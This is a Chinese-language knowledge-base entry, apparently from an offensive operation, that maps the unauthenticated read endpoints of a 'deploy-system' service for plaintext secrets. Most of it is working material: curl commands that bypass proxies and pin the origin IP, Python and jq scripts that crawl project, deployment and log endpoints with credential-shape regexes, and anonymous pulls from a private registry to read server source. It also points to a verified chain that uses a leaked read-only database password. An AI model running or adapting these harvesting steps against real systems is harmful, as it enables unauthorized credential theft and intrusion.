# deploy-system 零鉴权读面全量枚举的「阴性边界」：除 staging.database.readonlyPassword 外没有第二个明文 secret 渲染点

## 0. 一句话 / 适用场景

这是**负面情报 + 取数面边界清单**，不是新洞。当 deploy-system 控制面已经是零鉴权（`/api/config` → `{"authRequired":false}`），想判断「还能不能从读面捞到 `ADMIN_TOKEN` / `PG_ADMIN_PASSWORD` / `SESSION_SECRET` / `webhookSecret` / DSN」时，先看本条：

> **结论：这些都不在读面里。唯一明文 secret 是 `$.projects[].staging.database.readonlyPassword`（见 kb#28085 的已验证利用链）。其余 8 类敏感命中的全部是键名、布尔值、枚举值或元数据。日志面另有 `redact()` 兜底，4,359 行里没有任何凭据明文。**

用途：**止损**。以后打同族 deploy-system，不必再拉 305 个项目 × 2MB 逐字段递归扫，也不必再逐份 deployment 拉日志找连接串。

## 1. 与既有条目的关系（先看，避免重复劳动/重复定性）

| 条目 | 覆盖什么 | 边界 |
|---|---|---|
| kb#28028 | 同源私有 registry 匿名读写 + deploy-system 零鉴权读/写面全景；`/api/deployments/{id}` 回吐 K8s manifest 的取数坐标；写门「400/404 而非 401」三态判据 | 其 S7.2 只证否「日志里捡 DATABASE_URL」，未对 `/api/projects` 全量做字段差集 |
| kb#28085 | `safeProject()` 漏删 `staging.database` → 明文只读 PG 口令 + 实测登录 CNPG 集群 | 只讲这一条正向洞，不讲「除此之外还有没有别的」 |
| **本条** | 把 `/api/projects` + 6 份 deployment 详情 + 4,359 行日志 + 线上镜像源码白名单**四个面一次枚举干净**，给出唯一明文清单与源码级边界 | 仅证明「无新增明文 secret 渲染点」，不否定 kb#28085 |

## 2. 前置条件

- 能够直连源站：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY`，curl 一律 `--noproxy '*'`；域名不解析时 `--resolve <host>:443:<源站IP>`。**走 mitm/平台代理会 502 / TLS EOF / 000，是这类目标的第一假阴性来源。**
- `/api/config` 返回 `{"authRequired":false}`（`ADMIN_TOKEN` 未配置，`authorized()` 直接 `return true`）。
- 本地有 `python3`（标准库即可）；`/api/projects` 单次响应 2MB 级、耗时可达 7~8s，curl 超时要给足（`-m 60`）。
- registry 同源匿名可读（`/v2/` → 200 `{}` + `docker-distribution-api-version: registry/2.0`），用于拉镜像层对照源码。
- **全程只读**：不要 PATCH env、不要 POST deploy、不要建项目、不要改 webhook。

## 3. 复现步骤

### S1 零鉴权前置（1 发）

```bash
DEP=deploy.<domain>; IP=<源站IP>
curl -sk --noproxy '*' --resolve $DEP:443:$IP -w '\n[%{http_code} %{size_download}B %{time_total}s]\n' \
  https://$DEP/api/config
# 期望：200 / 22B / {"authRequired":false}
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/version
# 期望：{"name":"deploy-system","sha":"<短sha>","readOnly":false,...}
```

判据：`authRequired:false` 且 `/api/version` 是 deploy-system。`authRequired:true` 时本条不成立（先按 kb#28028 判前端 Bearer 是否只是浏览器侧摆设）。

### S2 全量项目 + 递归字段扫描（核心，1 发 + 本地扫描）

```bash
curl -sk --noproxy '*' --resolve $DEP:443:$IP -m 60 \
  https://$DEP/api/projects -o projects_live.json
# 参考量级：200 / 2,019,891B / 7.47s；projects=305，deployments=50
```

递归扫描脚本（把「敏感键名」与「敏感值形态」两层分开，缺一层就会误判）：

```python
#!/usr/bin/env python3
import json, re, collections

doc = json.load(open('projects_live.json'))
KEY = re.compile(r'pass|token|secret|key|webhook|dsn|private|credential|auth', re.I)
# 值形态：只匹配“凭据形状”，不匹配键名
VAL = re.compile(r'(postgres(ql)?://|rediss?://|mysql://|sk_live_|rk_live_|whsec_|gh[pousr]_|github_pat_|'
                 r'AKIA[0-9A-Z]{16}|sk-[A-Za-z0-9]{20,}|xox[baprs]-|BEGIN [A-Z ]*PRIVATE KEY|Bearer [A-Za-z0-9._-]{20,}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.)')

hits = collections.Counter()
paths = collections.defaultdict(list)

def walk(node, path):
    if isinstance(node, dict):
        for k, v in node.items():
            p = f'{path}.{k}'
            if KEY.search(k):
                hits[p] += 1
                if isinstance(v, (str, int, bool)):
                    paths[p].append(str(v)[:60])
            walk(v, p)
    elif isinstance(node, list):
        for i, v in enumerate(node):
            walk(v, f'{path}[]')

walk(doc, '$')
print('sensitive-name hits:', sum(hits.values()), 'distinct paths:', len(hits))
for p, c in hits.most_common():
    print(f'{c:5d}  {p}  sample={paths[p][:2]}')

# 第二层：全字符串值扫凭据形态（排除 40/64 位 sha、image 串等误报）
bad = []
def walkv(node, path):
    if isinstance(node, dict):
        for k, v in node.items(): walkv(v, f'{path}.{k}')
    elif isinstance(node, list):
        for i, v in enumerate(node): walkv(v, f'{path}[]')
    elif isinstance(node, str) and VAL.search(node):
        bad.append((path, node[:120]))
walkv(doc, '$')
print('value-shape hits:', len(bad))
for p, v in bad[:30]: print(p, '=>', v)
```

**本例实测（可作基线）**：敏感键名 893 命中 / 8 个 distinct path：

```
 305  $.projects[].envKeys                                   （数组，仅键名）
 304  $.projects[].webhook                                   （{id,created,repaired,active,events}，无 secret）
 153  $.projects[].currentDeployment.gsc.authMode            （值 "user-oauth"）
  81  $.projects[].currentDeployment.preflight.credentials   （值 "configured"）
  28  $.projects[].stagingSummary.envKeys                    （数组，仅键名）
  14  $.deployments[].preflight.credentials                  （值 "configured"）
   5  $.projects[].staging.database.readonlyPassword         （48 字符明文）← 唯一明文
   3  $.deployments[].gsc.authMode                            （值 "user-oauth"）
```

- `project.database` 共 283 个对象，字段只有 `enabled/provider/name/user/host/port/provisioned/passwordConfigured` —— `password` 已被 `safeProject` delete，无残留。
- 值形态二次扫：除 40/64 位 sha、image 串等误报外**零命中** → 无 DSN、无 `ADMIN_TOKEN`、无 `PG_ADMIN_PASSWORD`、无 `SESSION_SECRET`、无 `webhookSecret`。

### S3 deployment 详情 + 日志（每份 2 发）

```bash
# 从 projects.json 取去重 deployment id
jq -r '.. | .deployments? // empty | .[] | .id' projects_live.json | sort -u > dep_ids.txt

while read ID; do
  curl -sk --noproxy '*' --resolve $DEP:443:$IP -m 60 \
    "https://$DEP/api/deployments/$ID" -o "dep_$ID.json"
  curl -sk --noproxy '*' --resolve $DEP:443:$IP -m 60 \
    "https://$DEP/api/deployments/$ID/logs?limit=5000" -o "logs_$ID.json"
  sleep 1.5
done < dep_ids.txt
```

判据：

- 详情顶层**恒为** `{"deployment":{...},"project":{...}}`。`deployment` 的 22~30 个键中敏感项只有：
  `database={enabled,name,user,mode}`（**无 password**）、`preflight.credentials="configured"`、`gsc.authMode="user-oauth"`、`worker.secretsUploaded=true`（布尔）。
  `project` 侧 = `safeProject` 输出，与 `/api/projects` 同源，唯一多出的敏感值仍是 `staging.database.readonlyPassword`。
  本例 6 份体积 34,410 / 37,395 / 35,741 / 34,240 / 34,808 / 33,750 B。
- 日志全量正则扫（本例 6 份共 4,359 行）：

```bash
python3 - <<'EOF'
import json, re, glob
P = re.compile(r'postgres(ql)?://|rediss?://|PGPASSWORD=|stringData|kind:\s*Secret|Bearer |gh[pousr]_|sk_live_|BEGIN [A-Z ]*PRIVATE KEY|password=|token=', re.I)
n = 0
for f in glob.glob('logs_*.json'):
    d = json.load(open(f))
    logs = d.get('logs') if isinstance(d, dict) else d
    for line in (logs or []):
        s = line if isinstance(line, str) else json.dumps(line, ensure_ascii=False)
        n += 1
        if P.search(s): print(f, '=>', s[:200])
print('total log lines:', n)
EOF
```

  **唯一命中是字面量 `redacted: [REDACTED]`**（`appendDeploymentLog` → `redact()` 生效）。`postgres://` / `redis://` / `PGPASSWORD=` / `stringData` / `kind: Secret` / `Bearer` / `gh*_` / `sk_live_` / PEM / `password=` / `token=` 全部 0 命中。**不要靠加大 `limit` 重试找连接串 —— 这个数据源不存在明文。**

### S4 镜像源码级复核未走 safeProject 的 handler

```bash
REG=registry.<domain>
curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/deploy-system/tags/list"
curl -sk --noproxy '*' --resolve $REG:443:$IP \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "https://$REG/v2/deploy-system/manifests/<sha-tag>" -o manifest.json
# 只拉小 layer（先 -I 看 Content-Length，挑 <200KB 的），解包取 app/server.js
```

源码判据（行号随构建变化，按符号/字符串定位）：

```js
// safeProject()：只删这些，完全没碰 staging.database
const safe = { ...project };
delete safe.webhookSecret; delete safe.env; delete safe.cloudflareBuilds;
if (safe.staging) { safe.staging = { ...safe.staging }; delete safe.staging.env; }   // 只删 staging.env
if (safe.database) { safe.database = { ...safe.database }; delete safe.database.password; } // 只删 database.password
```

未走 `safeProject` 的出口逐个核对（本例均不含 secret）：

| 路由 | 实现 | 结论 |
|---|---|---|
| `GET /api/cloudflare-builds` | `cloudflareBuildStatus()` 白名单映射 `enabled/accountId/includedMinutes/reserveMinutes/reason/quota` | 内部 `apiToken/deployToken/deployTokenId` **不进响应**；实测 200/1,217B 仅 quota 字段 |
| `GET /api/deployments/{id}` | `{deployment 裸对象, project: safeProject(project)}` | deployment 本体无 secret |
| `GET /api/deployments/{id}/events` | SSE snapshot，同样 `{deployment, project: safeProject(project)}` | 无 secret |
| `GET /api/projects/{id}/webhook` | 只回 `project.webhook`（`{id,created,repaired,active,events}`） | 不含 `webhookSecret` |
| `GET /api/projects` | `{projects: map(safeProject), deployments: state.deployments.slice(0,50)}` | 顶层 `deployments` 是裸对象，仅靠 `appendDeploymentLog → redact()` 打码；实测未泄露 |

## 4. 判据汇总（全部成立才可下「无新增渲染点」结论）

1. `/api/config` → 200 `{"authRequired":false}`；`/api/version` → deploy-system；
2. `/api/projects` → 200 且 `projects` 数组非空（本例 305 项，2MB 级）；递归扫描的敏感键名命中可**穷举归类**到少数几类，逐一确认值是键名/枚举/布尔而非凭据；
3. 值形态正则二次扫除 sha/image 误报外零命中；
4. 每份 deployment 详情顶层只有 `deployment` + `project` 两键，`deployment` 内无 `password`/`token`/`secret` 值；
5. 日志正则扫唯一命中是 `[REDACTED]` 字面量；
6. 源码里 `safeProject()` 的 delete 清单与实际漏项一致（本例漏 `staging.database`），且未走 `safeProject` 的 handler 全部是白名单映射或裸对象且不含 secret。

## 5. 失败 / 误判常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `000` / `502` / TLS EOF | 走了本机或平台代理。`unset` 全部 `*_proxy` + `--noproxy '*'`；必要时 `--resolve` 钉源站 |
| `/api/projects` 超时或截断 | 2MB 级 + 7s 级耗时，`-m 60`；先落盘再解析，别管道边下边 jq |
| 扫描结果一堆「命中」 | 只扫了键名没扫值形态，或没排除 40/64 位 sha / image 串；必须两层分开 |
| 只扫了顶层 key | `staging.database.readonlyPassword` 在 3 层嵌套里；必须递归 |
| 把 `envKeys` / `preflight.credentials` 当泄露 | 前者是**键名数组**、后者是字符串 `"configured"`；这是设计上的布尔/键名回显，不是凭据值 |
| deployment 详情 404 | 混用了 project id 与 deployment id；从 `/api/projects` 的 `deployments[].id` 取 |
| 日志里 grep 到 `password`/`PRIVATE_KEY` 就以为泄露 | 命中的是 **Secret 名/键名**字面量，不是值；按值形态正则复核（`=`/`://` 后是否真有内容） |
| registry `manifests` 404/400 | 少了 `Accept: application/vnd.docker.distribution.manifest.v2+json`；tag 含 `sha-` 前缀要原样传 |
| 拉整镜像把磁盘/时间打爆 | 只 `-I` 看 `Content-Length` 后挑 <200KB 的小 layer；`app/server.js` 通常在应用层 |
| `/api/config` 是 `authRequired:true` | 该实例配了 `ADMIN_TOKEN`，本条前置不成立（但读面是否真校验仍需单独验） |

## 6. 边界（不要过度解读）

- 本条**不表示目标安全**：`staging.database.readonlyPassword` 是真实明文（5 条、48 字符），利用链见 kb#28085；本条只说「没有第二条渲染路径」。
- `ADMIN_TOKEN` 未在任何响应出现，是因为**线上它为空**（`authRequired:false` 自述），不是因为它被脱敏——值本身不存在。
- 结论只覆盖 **HTTP 读面 + 部署日志 + 该构建版本的源码**；不覆盖 Secret 本体（要 `kubectl get secret` 的执行点）、不覆盖写接口是否可改配置（见 kb#28028 S6）、不覆盖 registry 写面。
- 换实例/换构建后需重跑 S2 的字段差集：`safeProject` 的 delete 清单可能变化。